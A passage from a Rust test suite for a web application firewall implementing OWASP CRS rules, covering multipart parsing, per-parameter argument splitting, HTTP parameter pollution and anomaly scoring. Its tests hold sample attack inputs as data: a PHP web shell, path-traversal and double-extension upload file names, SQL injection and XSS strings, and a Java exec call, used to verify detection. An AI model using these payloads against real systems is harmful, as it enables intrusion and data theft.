        // and a parameter carrying them is exactly what these rules are for.
        // This half is what stops the fix above from degenerating into "stop
        // looking at request bodies".
        let as_field = format!("--b\r\nContent-Disposition: form-data; name=\"doc\"\r\n\r\n{content}\r\n--b--\r\n");
        assert!(
            checker.check(&multipart_ctx("b", &as_field, 1)).is_some(),
            "a non-file part must keep its coverage"
        );
    }

    /// Moving a payload into a file part is not an evasion channel.
    ///
    /// It is the first thing to check when a detection surface is narrowed, and
    /// the answer is that the narrowing tracks how the *origin* parses the same
    /// envelope: `filename=` is what puts a part in PHP's `$_FILES` instead of
    /// `$_POST`, and the equivalent split in Rails, Django, multer and Spring.
    /// A payload the application will never evaluate as a parameter is not an
    /// injection into that application — what it becomes is a stored file, and
    /// the rules that police stored files read the declared name, which is
    /// still fully inspected.
    #[test]
    fn a_file_part_is_not_a_hiding_place_for_the_rules_that_matter() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let upload = |disposition: &str, payload: &str| {
            format!("--b\r\nContent-Disposition: form-data; {disposition}\r\n\r\n{payload}\r\n--b--\r\n")
        };
        // Every one of these is judged on the *file name*, which is where the
        // upload attacks that matter actually live.
        for disposition in [
            "name=\"f\"; filename=\"shell.php\"",
            "name=\"f\"; filename=\"cmd.jsp\"",
            "name=\"f\"; filename=\"../../etc/passwd\"",
            "name=\"f\"; filename=\"a.php;.jpg\"",
            "name=\"f\"; filename=\"x'or 1=1--.png\"",
        ] {
            let body = upload(disposition, "harmless bytes");
            assert!(
                checker.check(&multipart_ctx("b", &body, 1)).is_some(),
                "PL1: hostile upload not caught: {disposition}"
            );
        }
        // And a part with no `filename=` is a parameter however it is dressed:
        // a `Content-Type: application/pdf` on a non-file part does not buy
        // silence, because the origin will not treat it as a file either.
        let disguised = "--b\r\nContent-Disposition: form-data; name=\"c\"\r\nContent-Type: application/pdf\r\n\r\n\
             <?php system($_GET['c']); ?>\r\n--b--\r\n";
        assert!(
            checker.check(&multipart_ctx("b", disguised, 1)).is_some(),
            "a web shell in a non-file part must still be caught"
        );
    }

    /// A `multipart/form-data` content type over a body that carries no such
    /// boundary must not hide that body from the `REQUEST_BODY` rules.
    ///
    /// Reducing an envelope to its (zero) part payloads is what a parser does;
    /// handing the rules an empty string for a body full of bytes is a bypass,
    /// and one an attacker reaches by setting a header.
    #[test]
    fn a_multipart_header_over_a_non_multipart_body_does_not_hide_it() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        // The payload is a `REQUEST_BODY` rule's (CRS-944100), because
        // `REQUEST_BODY` is the only collection a body no processor could parse
        // populates — upstream forces it with CRS-901340's
        // `ctl:forceRequestBodyVariable=On` for exactly this case.
        let payload = "java.lang.Runtime.getRuntime().exec(\"id\")";
        let ctx = multipart_ctx("nothing-matches-this", payload, 1);
        let view = RequestView::new(&ctx);
        assert_eq!(
            view.body.as_ref(),
            payload,
            "an unparseable envelope falls back to the whole body"
        );
        assert!(
            view.args_post().values().next().is_none(),
            "an envelope that yielded no parts yields no parameters either"
        );
        assert!(
            fires(&checker, "CRS-944100", &ctx),
            "the fallback body is read by the `REQUEST_BODY` rules"
        );
        // Starting the body, it is refused outright: a non-empty body that
        // yields no part is a strict multipart error.
        let verdict = checker.check(&ctx);
        assert_eq!(
            verdict.as_ref().and_then(|d| d.rule_id.as_deref()),
            Some(MULTIPART_STRICT_RULE_ID),
            "{verdict:?}"
        );
        // A later window of a larger body is an unparsed slice, not an error,
        // and the fallback alone has to catch the payload.
        let mut window = multipart_ctx("nothing-matches-this", payload, 1);
        window.content_length = 1 << 20;
        let verdict = checker.check_with_body(&window, None, Some(BodyWindow { offset: 61_440 }), None);
        assert_eq!(
            verdict.as_ref().and_then(|d| d.rule_id.as_deref()),
            Some("CRS-944100"),
            "a body must not become invisible by declaring a boundary: {verdict:?}"
        );
    }

    /// Strict multipart errors are decided per buffer: only one that carries
    /// body bytes can fail, and "no part" only for a buffer that starts the
    /// body, whatever length the request declared, because a later gateway
    /// window of a large upload holds no delimiter at all.
    #[test]
    fn strict_multipart_errors_need_a_body_and_no_parts_needs_the_body_start() {
        const LATER: Option<u64> = Some(61_440);
        let strict = |content_type: &str, body: &str, content_length: u64, offset: Option<u64>| {
            let mut ctx = make_ctx_with_body(body, 1);
            ctx.content_length = content_length;
            ctx.headers.insert("content-type".to_owned(), content_type.to_owned());
            RequestView::in_body(&ctx, offset.map(|offset| BodyWindow { offset }))
                .multipart_error
                .map(|(error, _)| error)
        };
        let honest = "--b\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\nx\r\n--b--\r\n";
        let whole = u64::try_from(honest.len()).unwrap_or(u64::MAX);
        let after_close = format!("{honest}--b\r\nContent-Disposition: form-data; name=\"g\"\r\n\r\ny\r\n");

        // The header phase has no body and refuses nothing.
        assert_eq!(strict("multipart/form-data", "", 100, None), None);
        assert_eq!(
            strict("multipart/form-data; boundary=a; boundary=b", "", 100, None),
            None
        );
        // A header-level error fails any buffer with bytes in it.
        for offset in [None, Some(0), LATER] {
            assert_eq!(
                strict("multipart/form-data", honest, whole, offset),
                Some(StrictError::MissingBoundary)
            );
            assert_eq!(
                strict("multipart/form-data; boundary=a; boundary=b", honest, 1 << 20, offset),
                Some(StrictError::DuplicateBoundary)
            );
            assert_eq!(
                strict(
                    "multipart/form-data; charset=\"boundary=zz\"; boundary=b",
                    honest,
                    0,
                    offset
                ),
                Some(StrictError::AmbiguousBoundary)
            );
            assert_eq!(
                strict("multipart/form-data; boundary=\"a;b\"", honest, whole, offset),
                Some(StrictError::InvalidBoundary)
            );
            // So does a delimiter line after the close, in any window.
            assert_eq!(
                strict("multipart/form-data; boundary=b", &after_close, 1 << 20, offset),
                Some(StrictError::DelimiterAfterClose)
            );
        }
        // No part: for a buffer that starts the body, be it the whole body,
        // the first window of a larger one, or a chunked body of unknown
        // length; never for a later window.
        for content_length in [11, 1 << 20, 0] {
            for offset in [None, Some(0)] {
                assert_eq!(
                    strict("multipart/form-data; boundary=b", "hello world", content_length, offset),
                    Some(StrictError::NoParts),
                    "{content_length} @ {offset:?}"
                );
            }
            assert_eq!(
                strict("multipart/form-data; boundary=b", "hello world", content_length, LATER),
                None
            );
        }
        // Neither a well-formed envelope nor an empty form is an error.
        for offset in [None, Some(0), LATER] {
            assert_eq!(strict("multipart/form-data; boundary=b", honest, whole, offset), None);
            assert_eq!(strict("multipart/form-data; boundary=b", "--b--\r\n", 7, offset), None);
            assert_eq!(strict("application/json", "hello world", 11, offset), None);
        }
    }

    /// A strict multipart refusal stays out of the community feed; every other
    /// CRS verdict goes in, as before.
    #[test]
    fn only_a_strict_multipart_refusal_stays_out_of_the_community_feed() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let mut strict = make_ctx_with_body("hello world", 1);
        strict
            .headers
            .insert("content-type".to_owned(), "multipart/form-data; boundary=b".to_owned());
        let refusal = checker
            .check(&strict)
            .unwrap_or_else(|| panic!("no-part body must be refused"));
        assert_eq!(refusal.rule_id.as_deref(), Some(MULTIPART_STRICT_RULE_ID));
        assert!(!OWASPCheck::reports_to_community(&refusal));

        let attack = multipart_ctx(
            "b",
            "--b\r\nContent-Disposition: form-data; name=\"bio\"\r\n\r\n<details open ontoggle=alert(1)>\r\n--b--\r\n",
            1,
        );
        let verdict = checker
            .check(&attack)
            .unwrap_or_else(|| panic!("the XSS must be caught"));
        assert_ne!(verdict.rule_id.as_deref(), Some(MULTIPART_STRICT_RULE_ID));
        assert!(OWASPCheck::reports_to_community(&verdict));
    }

    /// A strict error is refused before any rule reads the body, with its own
    /// rule id and the reason in the detail; a host without CRS is untouched.
    #[test]
    fn a_strict_multipart_error_blocks_before_the_rules() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let body = "--b\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\nhello\r\n--b--\r\n";
        let mut ctx = make_ctx_with_body(body, 1);
        ctx.headers.insert(
            "content-type".to_owned(),
            "multipart/form-data; boundary=zz; boundary=b".to_owned(),
        );
        let verdict = checker.check(&ctx);
        let result = verdict.as_ref();
        assert_eq!(
            result.and_then(|d| d.rule_id.as_deref()),
            Some(MULTIPART_STRICT_RULE_ID)
        );
        assert!(
            result.is_some_and(|d| d.phase == Phase::Owasp && d.detail.contains("(duplicate_boundary)")),
            "{verdict:?}"
        );

        let mut off = ctx.clone();
        off.host_config = Arc::new(HostConfig {
            defense_config: DefenseConfig {
                owasp_set: false,
                ..DefenseConfig::default()
            },
            ..HostConfig::default()
        });
        assert!(checker.check(&off).is_none(), "CRS off means no CRS verdict");
    }

    /// On a `log_only` host the window that holds a strict multipart error
    /// is read by the rules too, as `ModSecurity` in `DetectionOnly` goes on
    /// after 200003: the audit log has the refusal under 200003 and the
    /// rules' own lines, and the window's result is still the refusal. A
    /// blocking host refuses before the rules read anything, as before.
    #[test]
    fn a_log_only_host_still_runs_the_rules_over_a_strict_multipart_error() {
        let (checker, mut worker) =
            with_audit(OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default()));
        let part = |headers: &[&str], value: &str| {
            let mut out = "--boundary\r\n".to_owned();
            for header in headers {
                out.push_str(header);
                out.push_str("\r\n");
            }
            out.push_str("\r\n");
            out.push_str(value);
            out.push_str("\r\n");
            out
        };
        let close = "--boundary--\r\n";
        let utf7 = "Content-Type: text/plain; charset=utf-7";
        let field = |name: &str| format!("Content-Disposition: form-data; name=\"{name}\"");
        let sqli = "x' union select username,password from users-- -";
        // The ftw test 922120-1: its `charset=utf-7` part is refused, and
        // its `Content-Transfer-Encoding` is what CRS-922120 matches.
        let ftw = part(
            &[&field("flavors"), "Content-Transfer-Encoding: 8bit", utf7],
            "Pineapple. Pizza.",
        ) + close;
        let sqli_first = [part(&[&field("q")], sqli), part(&[&field("r"), utf7], "hello")].concat() + close;
        let utf7_first = [part(&[&field("r"), utf7], "hello"), part(&[&field("q")], sqli)].concat() + close;
        for (label, body, rule) in [
            ("ftw 922120-1", ftw, "922120"),
            ("a SQLi field, then a utf-7 part", sqli_first, "942100"),
            ("a utf-7 part, then a SQLi field", utf7_first, "942100"),
        ] {
            for log_only in [true, false] {
                let mut ctx = multipart_ctx("boundary", &body, 1);
                let mut host = HostConfig::clone(&ctx.host_config);
                host.log_only_mode = log_only;
                ctx.host_config = Arc::new(host);
                let context = format!("{label}, log_only {log_only}");
                let verdict = checker.check(&ctx);
                assert!(
                    verdict.as_ref().is_some_and(|d| {
                        d.rule_id.as_deref() == Some(MULTIPART_STRICT_RULE_ID) && d.detail.contains("(part_charset)")
                    }),
                    "{context}: {verdict:?}"
                );
                let audit = worker.drain_to_string();
                if log_only {
                    assert!(
                        audit.contains("[id \"200003\"]") && audit.contains("(part_charset)"),
                        "{context}: {audit}"
                    );
                    assert!(audit.contains(&format!("[id \"{rule}\"]")), "{context}: {audit}");
                } else {
                    assert!(audit.is_empty(), "{context}: refused before the rules: {audit}");
                }
            }
        }
    }

    /// A chain the memo can see: interned, and one that changes its input.
    fn interned_lowercase() -> TransformChain {
        let mut loader = Loader::new(None);
        loader
            .transform_chain("test", &["lowercase".to_owned()])
            .unwrap_or_else(|e| panic!("BUG: lowercase is a known transform: {e:?}"))
    }

    /// Two same-length values that are not borrowed from the request or the
    /// view never share a memo entry — proven without relying on what the
    /// allocator does, by reusing *one* buffer, so the address and the length
    /// are the same by construction and only the text differs.
    #[test]
    fn owned_values_never_share_a_memo_entry() {
        let ctx = make_ctx_with_body("", 1);
        let view = RequestView::new(&ctx);
        let chain = interned_lowercase();
        assert_ne!(chain.id, TransformChain::UNINTERNED, "the memo must be in play");

        let mut value = String::from("s.php");
        let address = value.as_ptr();
        let first = view.unmemoised(|| view.transformed(&chain, &value));
        assert_eq!(first, None, "already lower-case");
        value.make_ascii_uppercase();
        assert_eq!((value.as_ptr(), value.len()), (address, 5), "same address, same length");
        let second = view.unmemoised(|| view.transformed(&chain, &value));
        assert_eq!(
            second.as_deref(),
            Some("s.php"),
            "the second text, not the first one's answer"
        );
        assert!(view.memo.borrow().is_empty(), "an owned value never enters the memo");

        // The control: the same two calls through the memo do collide, which
        // is exactly why owned values must stay out of it.
        let mut value = String::from("s.php");
        let _ = view.transformed(&chain, &value);
        value.make_ascii_uppercase();
        assert_eq!(view.transformed(&chain, &value), None, "a stale memo entry");

        // The owned scalar fields are tested under the bypass.
        let mut ctx = make_ctx_with_body("", 1);
        ctx.path = "/Upload/X.PHP".to_owned();
        ctx.query = "a=1&b=2".to_owned();
        ctx.content_length = 12_345;
        let view = RequestView::new(&ctx);
        for field in [Field::ContentLength, Field::PathLength, Field::QueryArgCount] {
            let mut seen = Vec::new();
            field.any_value_masked(&view, Sides::ALL, |value| {
                seen.push(value.to_owned());
                let _ = view.transformed(&chain, value);
                false
            });
            assert_eq!(seen.len(), 1, "{field:?}");
        }
        assert!(view.memo.borrow().is_empty(), "no owned scalar reached the memo");
        // A value the view owns still does.
        let _ = Field::Path.any_value_masked(&view, Sides::ALL, |value| view.transformed(&chain, value).is_some());
        assert_eq!(view.memo.borrow().len(), 1);
    }

    /// The ENG-04 envelope: two file names that decode lossily to the same
    /// length. Materialised in the view, both are alive at once, so they have
    /// distinct addresses and distinct memo entries whatever the allocator
    /// does, and each keeps its own transformed text.
    #[test]
    fn materialised_file_names_keep_their_own_memo_entries() {
        let mut body =
            b"--B0undary\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"A\xff.TXT\"\r\n\r\nhello\r\n"
                .to_vec();
        body.extend_from_slice(
            b"--B0undary\r\nContent-Disposition: form-data; name=\"doc\"; filename=\"s\xff.php\"\r\n\r\nx\r\n--B0undary--\r\n",
        );
        let mut ctx = make_ctx_with_body("", 1);
        ctx.body_preview = Bytes::from(body);
        ctx.content_length = u64::try_from(ctx.body_preview.len()).unwrap_or(u64::MAX);
        ctx.headers.insert(
            "content-type".to_owned(),
            "multipart/form-data; boundary=B0undary".to_owned(),
        );
        let view = RequestView::new(&ctx);
        let chain = interned_lowercase();

        let files = view.multipart_files();
        let [decoy, real] = files else {
            panic!("two file parts, got {files:?}");
        };
        assert!(
            decoy.contains('\u{fffd}') && real.contains('\u{fffd}'),
            "lossy names: {decoy:?} {real:?}"
        );
        assert_eq!(decoy.len(), real.len(), "the same lossy length");
        assert_ne!(decoy.as_ptr(), real.as_ptr(), "two live values, two addresses");

        let field = Field::Multi(Surfaces(Surfaces::FILES));
        for _ in 0..3 {
            let mut seen = Vec::new();
            field.any_value_masked(&view, Sides::ALL, |value| {
                seen.push(
                    view.transformed(&chain, value)
                        .map_or_else(|| value.to_owned(), |t| t.to_string()),
                );
                false
            });
            assert_eq!(seen, ["a\u{fffd}.txt", "s\u{fffd}.php"]);
        }
        assert_eq!(view.memo.borrow().len(), 2, "one entry per name, reused across reads");
        assert!(
            std::ptr::eq(view.multipart_files(), files),
            "the collection is materialised once per view"
        );

        let checker = OWASPCheck::from_directory(&crs_dir());
        assert!(fires(&checker, "CRS-933110", &ctx), "the real name is the one tested");
    }

    /// `FILES` is a surface a rule has to ask for by name — it is not part of
    /// `all`, and no rule acquires it by accident.
    #[test]
    fn the_multipart_surfaces_are_not_in_the_all_field() {
        for bit in [Surfaces::FILES, Surfaces::FILES_NAMES, Surfaces::MULTIPART_PART_HEADERS] {
            assert!(!Surfaces::ALL.has(bit), "`all` must not cover a multipart surface");
        }
        // And every spelling the converter can emit resolves to exactly one.
        for (name, bit) in [
            ("files", Surfaces::FILES),
            ("files_names", Surfaces::FILES_NAMES),
            ("multipart_part_headers", Surfaces::MULTIPART_PART_HEADERS),
        ] {
            let parsed = Surfaces::parse(name).expect("BUG: surface name is in Surfaces::NAMED");
            assert_eq!(parsed, Surfaces(bit), "{name}");
        }
    }

    /// The word-at-a-time encoded-ness guard must agree with a plain byte scan
    /// for every input — it decides whether a value is decoded at all, so a
    /// false negative is a silent bypass.
    #[test]
    fn may_be_encoded_word_scan_agrees_with_a_byte_scan() {
        fn naive(s: &str) -> bool {
            s.bytes().any(|b| b == b'%' || b == b'+')
        }
        let mut cases: Vec<String> = vec![
            String::new(),
            "%".into(),
            "+".into(),
            "中文参数值没有转义".into(),
            "\u{0}\u{1}\u{7f}\u{80}".into(),
        ];
        // A marker at every offset of every length across the 8-byte word
        // boundary, plus the all-clear strings of the same lengths.
        for len in 0..40usize {
            let clear = "a".repeat(len);
            cases.push(clear.clone());
            for pos in 0..len {
                for marker in ['%', '+'] {
                    let mut s: Vec<char> = clear.chars().collect();
                    if let Some(slot) = s.get_mut(pos) {
                        *slot = marker;
                    }
                    cases.push(s.into_iter().collect());
                }
            }
            // High-bit bytes stress the borrow trick's `& !word` term.
            cases.push("\u{ff}".repeat(len));
            cases.push(format!("{}%", "\u{80}".repeat(len)));
        }
        for case in &cases {
            assert_eq!(
                may_be_encoded(case.as_bytes()),
                naive(case),
                "word scan disagrees for {case:?} (len {})",
                case.len()
            );
        }
    }

    // ── Per-parameter `ARGS` ─────────────────────────────────────────────────

    /// The splitter's contract, including HTTP parameter pollution.
    #[test]
    fn args_are_split_before_they_are_decoded() {
        let args = decode_args("a=1&b=2");
        assert_eq!(
            args,
            vec![
                Arg {
                    name: "a".into(),
                    value: "1".into()
                },
                Arg {
                    name: "b".into(),
                    value: "2".into()
                },
            ]
        );

        // An encoded separator is part of the value, not a new member.  The old
        // decode-then-look approach turned `%26` into a `&` and `%3D` into an
        // `=`, so the rules saw parameters the origin never parses.
        assert_eq!(
            decode_args("q=a%26b%3Dc"),
            vec![Arg {
                name: "q".into(),
                value: "a&b=c".into()
            }]
        );

        // `+` is a space on a form surface, in the name as well as the value.
        assert_eq!(
            decode_args("full+name=Ada+Lovelace"),
            vec![Arg {
                name: "full name".into(),
                value: "Ada Lovelace".into()
            }]
        );

        // A member with no `=` is a *name*: `?phpsessid` is what CRS-943110
        // tests for, and reading it as an anonymous value would miss it.
        assert_eq!(
            decode_args("phpsessid"),
            vec![Arg {
                name: "phpsessid".into(),
                value: String::new()
            }]
        );

        // Empty members create no entry, as upstream.
        assert_eq!(
            decode_args("&&a=1&"),
            vec![Arg {
                name: "a".into(),
                value: "1".into()
            }]
        );
        assert_eq!(decode_args(""), [] as [Arg; 0]);
    }

    /// HTTP parameter pollution: repeats are kept, in order, never merged.
    ///
    /// An origin may take the first, the last, or all of them; a WAF that keeps
    /// only one has a bypass for whichever the origin picks.  PHP's `a[]=1&a[]=2`
    /// array syntax is two members named `a[]` — the brackets are the
    /// application's convention, not a parser construct, and `ModSecurity` does
    /// not fold them either.
    #[test]
    fn repeated_parameters_are_all_kept() {
        assert_eq!(
            decode_args("id=1&id=2"),
            vec![
                Arg {
                    name: "id".into(),
                    value: "1".into()
                },
                Arg {
                    name: "id".into(),
                    value: "2".into()
                },
            ]
        );
        assert_eq!(
            decode_args("a%5B%5D=1&a%5B%5D=2"),
            vec![
                Arg {
                    name: "a[]".into(),
                    value: "1".into()
                },
                Arg {
                    name: "a[]".into(),
                    value: "2".into()
                },
            ]
        );

        // Both values reach the rules: a payload hidden in the second copy of a
        // polluted parameter is still detected.
        let checker = OWASPCheck::from_directory(&crs_dir());
        let ctx = probe("GET", "/s", "id=1&id=1%27%20or%201%3D1--", &[], "", 1);
        assert!(
            checker.check(&ctx).is_some(),
            "the payload in the second copy of a polluted parameter must be caught"
        );
    }

    /// The member budget bounds the work without dropping bytes.
    #[test]
    fn the_arg_budget_hands_over_its_tail_instead_of_dropping_it() {
        use waf_common::MAX_FORM_ARGS;
        let surface = (0..MAX_FORM_ARGS + 500)
            .map(|i| format!("k{i}=v{i}"))
            .collect::<Vec<_>>()
            .join("&");
        let args = decode_args(&surface);
        assert_eq!(args.len(), MAX_FORM_ARGS, "member count is bounded");

        // Nothing is unscanned: the final member carries the whole unsplit
        // remainder, so a payload parked at parameter 5000 is still inspected.
        let last = args.last().expect("the budget produces a final member");
        assert!(last.name.is_empty(), "the overflow tail is not a parameter name");
        assert!(
            last.value
                .ends_with(&format!("k{}=v{}", MAX_FORM_ARGS + 499, MAX_FORM_ARGS + 499)),
            "the overflow tail reaches the end of the surface"
        );

        let padded = format!("{surface}&q=1%27%20or%201%3D1--");
        let checker = OWASPCheck::from_directory(&crs_dir());
        assert!(
            checker.check(&probe("GET", "/s", &padded, &[], "", 1)).is_some(),
            "a payload past the member budget must still be caught"
        );
    }

    /// `ARGS_NAMES` reads names, `ARGS` reads values, and neither sees the
    /// other's text.
    #[test]
    fn arg_names_and_values_are_separate_collections() {
        let yaml = |field: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-A\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: {field}\n    operator: contains\n    \
                 value: needle\n    action: block\n"
            )
        };
        let names = OWASPCheck::from_yaml(&yaml("args_names"));
        let values = OWASPCheck::from_yaml(&yaml("args"));

        let in_name = probe("GET", "/", "needle=1", &[], "", 1);
        let in_value = probe("GET", "/", "k=needle", &[], "", 1);
        assert!(names.check(&in_name).is_some());
        assert!(names.check(&in_value).is_none(), "a value is not a name");
        assert!(values.check(&in_value).is_some());
        assert!(values.check(&in_name).is_none(), "a name is not a value");
    }

    /// `ARGS_GET` is the query, `ARGS_POST` is a urlencoded body, and `ARGS` is
    /// both.
    #[test]
    fn get_and_post_arguments_are_distinguishable() {
        let yaml = |field: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-A\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: {field}\n    operator: contains\n    \
                 value: needle\n    action: block\n"
            )
        };
        let form = &[("content-type", "application/x-www-form-urlencoded")];
        let get = probe("GET", "/", "k=needle", &[], "", 1);
        let post = probe("POST", "/", "", form, "k=needle", 1);

        let args_get = OWASPCheck::from_yaml(&yaml("args_get"));
        assert!(args_get.check(&get).is_some());
        assert!(args_get.check(&post).is_none());

        let args_post = OWASPCheck::from_yaml(&yaml("args_post"));
        assert!(args_post.check(&get).is_none());
        assert!(args_post.check(&post).is_some());

        let args = OWASPCheck::from_yaml(&yaml("args"));
        assert!(args.check(&get).is_some());
        assert!(args.check(&post).is_some());

        // A JSON body is not a form, but upstream's JSON body processor puts its
        // leaves in the same collection, so `ARGS_POST` reads them here too.
        let json = probe(
            "POST",
            "/",
            "",
            &[("content-type", "application/json")],
            r#"{"k":"needle"}"#,
            1,
        );
        assert!(args_post.check(&json).is_some(), "a JSON leaf is an ARGS_POST member");
        assert!(
            OWASPCheck::from_yaml(&yaml("args_post_names")).check(&json).is_none(),
            "`k` is the member's name, `needle` is not"
        );
        // The raw body is still the raw body — the leaves are in addition to it,
        // never instead of it, for the rules that name `REQUEST_BODY`.
        assert!(OWASPCheck::from_yaml(&yaml("body")).check(&json).is_some());

        // The multipart processor fills the same collection from the parts that
        // are not files.
        let envelope = probe(
            "POST",
            "/",
            "",
            &[("content-type", "multipart/form-data; boundary=b")],
            "--b\r\nContent-Disposition: form-data; name=\"k\"\r\n\r\nneedle\r\n--b--\r\n",
            1,
        );
        assert!(
            args_post.check(&envelope).is_some(),
            "a non-file part is an ARGS_POST member"
        );
    }

    /// A form body is handed over as parameters **or** as one blob, never both.
    ///
    /// Both at once is what would re-create the cross-parameter matching this
    /// change removes.
    #[test]
    fn a_form_body_is_not_scanned_twice() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-A\n    name: t\n    category: test\n    \
                    severity: critical\n    paranoia: 1\n    field: args_post+body\n    operator: regex\n    \
                    value: '^tab=tab$'\n    action: block\n";
        let checker = OWASPCheck::from_yaml(yaml);
        let form = &[("content-type", "application/x-www-form-urlencoded")];
        assert!(
            checker.check(&probe("POST", "/", "", form, "tab=tab", 1)).is_none(),
            "the blob must stand aside once the parameters carry the same bytes"
        );
        // A body the splitter cannot read keeps its blob.
        let text = &[("content-type", "text/plain")];
        assert!(checker.check(&probe("POST", "/", "", text, "tab=tab", 1)).is_some());
    }

    /// The four rules the missing splitter held back, each verified on its own
    /// attack **and** on the ordinary traffic it used to blame.
    #[test]
    fn per_parameter_args_unblock_the_rules_that_needed_them() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        // CRS-942130: `TX:1 @streq %{TX.2}` is a `1=1` tautology test *inside one
        // parameter*.  It was refused outright because a whole query string
        // supplies the equality through its own `name=value` separator.
        assert!(
            checker.rules.iter().any(|r| r.id == "CRS-942130"),
            "CRS-942130 must be enforced"
        );
        for benign in ["tab=tab", "sort=sort&dir=asc", "view=view", "a=b&b=a"] {
            assert!(
                !fires(&checker, "CRS-942130", &probe("GET", "/s", benign, &[], "", 2)),
                "CRS-942130 must not fire on ?{benign}"
            );
        }
        for attack in ["id=1' or 1=1", "id=1%27%20or%201%3D1", "u=x' OR 'a'='a"] {
            assert!(
                fires(&checker, "CRS-942130", &probe("GET", "/s", attack, &[], "", 2)),
                "CRS-942130 must fire on ?{attack}"
            );
        }

        // CRS-942440: upstream exempts a value that *is* a bare token or a JWT.
        // The exemption reads `MATCHED_VARS` with an anchored pattern, so it can
        // only ever hold of a single parameter value.
        let jwt = "token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk";
        assert!(
            !fires(&checker, "CRS-942440", &probe("GET", "/api", jwt, &[], "", 2)),
            "a JWT must be exempt from the SQL-comment rule"
        );
        assert!(
            !fires(
                &checker,
                "CRS-942440",
                &probe("GET", "/api", "token=abc--def", &[], "", 2)
            ),
            "a bare token must be exempt"
        );
        assert!(
            fires(
                &checker,
                "CRS-942440",
                &probe("GET", "/s", "id=1%27%3B--%20", &[], "", 2)
            ),
            "a real comment sequence must still be caught"
        );

        // CRS-943110 / CRS-943120 are `^…$` anchored patterns on `ARGS_NAMES`;
        // against a whole query string they could never match anything.
        let off_domain = &[("referer", "https://evil.test/a"), ("host", "example.com")];
        let no_referer = &[("host", "example.com")];
        for query in ["PHPSESSID=abc123", "foo=1&jsessionid=xyz&bar=2"] {
            assert!(
                fires(&checker, "CRS-943110", &probe("GET", "/x", query, off_domain, "", 1)),
                "CRS-943110 must fire on ?{query} with an off-domain Referer"
            );
            assert!(
                fires(&checker, "CRS-943120", &probe("GET", "/x", query, no_referer, "", 1)),
                "CRS-943120 must fire on ?{query} with no Referer"
            );
        }
        // The anchor still holds: a parameter merely *containing* the token is
        // not a session id parameter.
        for query in ["my_phpsessid_backup=1", "q=phpsessid"] {
            assert!(
                !fires(&checker, "CRS-943110", &probe("GET", "/x", query, off_domain, "", 1)),
                "CRS-943110 must not fire on ?{query}"
            );
            assert!(
                !fires(&checker, "CRS-943120", &probe("GET", "/x", query, no_referer, "", 1)),
                "CRS-943120 must not fire on ?{query}"
            );
        }
    }

    /// A chain sees the parameter its head matched, not the surface it came
    /// from.
    #[test]
    fn a_chain_reads_the_parameter_its_head_matched() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-CHAIN\n    name: t\n    category: test\n    \
                    severity: critical\n    paranoia: 1\n    field: args\n    operator: contains\n    \
                    value: alpha\n    chain:\n      - field: matched_value\n        operator: contains\n        \
                    value: beta\n    action: block\n";
        let checker = OWASPCheck::from_yaml(yaml);
        assert!(
            checker.check(&probe("GET", "/", "x=alphabeta", &[], "", 1)).is_some(),
            "one parameter carrying both halves fires"
        );
        assert!(
            checker
                .check(&probe("GET", "/", "x=alpha&y=beta", &[], "", 1))
                .is_none(),
            "two parameters must not be stitched together"
        );
        // Every member is tried, not just the first that matched the head.
        assert!(
            checker
                .check(&probe("GET", "/", "x=alpha&y=alphabeta", &[], "", 1))
                .is_some(),
            "a later member that carries the whole chain still fires"
        );
    }

    /// Cookie names are their own collection, as `REQUEST_COOKIES_NAMES`.
    #[test]
    fn cookie_names_are_readable_apart_from_cookie_values() {
        let yaml = |field: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-C\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: {field}\n    operator: equals\n    \
                 value: needle\n    action: block\n"
            )
        };
        // `equals` is scalar-only, so use `contains` for the collection fields.
        let yaml = |field: &str| yaml(field).replace("operator: equals", "operator: contains");
        let names = OWASPCheck::from_yaml(&yaml("cookies_names"));
        let values = OWASPCheck::from_yaml(&yaml("cookies"));
        let in_name = probe("GET", "/", "", &[("cookie", "needle=1; other=2")], "", 1);
        let in_value = probe("GET", "/", "", &[("cookie", "k=needle; other=2")], "", 1);
        assert!(names.check(&in_name).is_some());
        assert!(names.check(&in_value).is_none());
        assert!(values.check(&in_value).is_some());
        assert!(values.check(&in_name).is_none());
    }

    // ── Anomaly scoring (upstream CRS 949110) ────────────────────────────────

    /// A rule set of `n` rules, each matching a distinct query parameter, at
    /// the given severity.  `severities[i]` backs parameter `p{i}`.
    fn scored_rules_yaml(severities: &[&str]) -> String {
        let mut yaml = String::from("version: \"1.0\"\nrules:\n");
        for (index, severity) in severities.iter().enumerate() {
            let _ = write!(
                yaml,
                "  - id: TEST-{index}\n    name: probe {index}\n    category: test\n    \
                 severity: {severity}\n    paranoia: 1\n    field: query\n    operator: contains\n    \
                 value: \"p{index}\"\n    action: block\n"
            );
        }
        yaml
    }

    fn scoring_ctx(query: &str) -> RequestCtx {
        make_ctx_with_query(query)
    }

    /// The four CRS severity names carry the weights upstream gives them in
    /// `REQUEST-901-INITIALIZATION.conf` (901320..901330).
    #[test]
    fn severity_names_carry_the_upstream_weights() {
        let scoring = AnomalyScoring::default();
        assert_eq!(scoring.score_for(Severity::Critical), 5);
        assert_eq!(scoring.score_for(Severity::Error), 4);
        assert_eq!(scoring.score_for(Severity::Warning), 3);
        assert_eq!(scoring.score_for(Severity::Notice), 2);
        assert_eq!(scoring.inbound_threshold, 5);

        assert_eq!(Severity::parse("CRITICAL"), Some(Severity::Critical));
